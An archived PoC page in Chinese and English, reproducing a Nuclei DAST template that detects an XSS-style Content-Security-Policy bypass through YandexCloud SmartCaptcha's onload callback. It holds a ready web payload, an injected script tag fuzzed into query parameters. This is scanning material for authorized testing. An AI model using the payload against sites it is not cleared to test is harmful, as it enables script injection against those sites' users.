---
title: 'yandexcloud-smartcaptcha-csp-bypass: Content-Security-Policy Bypass - YandexCloud SmartCaptcha'
cve: ''
severity: 中危
type: ''
vendor: ''
product: yandexcloud-smartcaptcha
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandexcloud-smartcaptcha-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ouJOJhRTh9LuiO7CEVsvt2B2Xylh7z-iq4Uhqwn1YXJg1Werm51fBkW1Z2YG2lo4HTycTSeKOZJyTqLkUZggAZQsl9eMqR45QQRZoRYEV6ClRXwQRcmofwXE4OQ7gev80wg48QbcHA
references:
- https://github.com/search?q=yandexcloud-smartcaptcha-csp-bypass
- https://yandex.cloud/en/services/smartcaptcha
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://whoerip.com/blog/how-to-bypass-yandex-smart-captcha/
- https://bernard-dali.github.io/yandex-captcha-bypass-example
- https://brightdata.com/products/web-unlocker/captcha-solver/yandex-captcha
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
---

# yandexcloud-smartcaptcha-csp-bypass: Content-Security-Policy Bypass - YandexCloud SmartCaptcha

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ouJOJhRTh9LuiO7CEVsvt2B2Xylh7z-iq4Uhqwn1YXJg1Werm51fBkW1Z2YG2lo4HTycTSeKOZJyTqLkUZggAZQsl9eMqR45QQRZoRYEV6ClRXwQRcmofwXE4OQ7gev80wg48QbcHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yandexcloud-smartcaptcha
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yandexcloud-smartcaptcha-csp-bypass

info:
  name: Content-Security-Policy Bypass - YandexCloud SmartCaptcha
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yandexcloud-smartcaptcha,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yandexcloud.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yandexcloud_smartcaptcha_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://smartcaptcha.yandexcloud.net/captcha.js?render=onload&onload=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yandexcloud_smartcaptcha_csp_xss == true"
# digest: 4b0a00483046022100bef8c2218d5be5dd7bde364403dac6a249bc88655bf6fd1807b79b27f9e17788022100d5132299c9cf9eb3ab2188eeb67ec2bf21da6166deda304183c10bf5e24b0ce1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yandexcloud-smartcaptcha-csp-bypass-content-security-policy-bypass-yandexcloud-smartcaptch.yaml`](../../pocs/2025/2025_yandexcloud-smartcaptcha-csp-bypass-content-security-policy-bypass-yandexcloud-smartcaptch.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandexcloud-smartcaptcha-csp-bypass.yaml
- https://github.com/search?q=yandexcloud-smartcaptcha-csp-bypass
- https://yandex.cloud/en/services/smartcaptcha
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://whoerip.com/blog/how-to-bypass-yandex-smart-captcha/
- https://bernard-dali.github.io/yandex-captcha-bypass-example
- https://brightdata.com/products/web-unlocker/captcha-solver/yandex-captcha
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
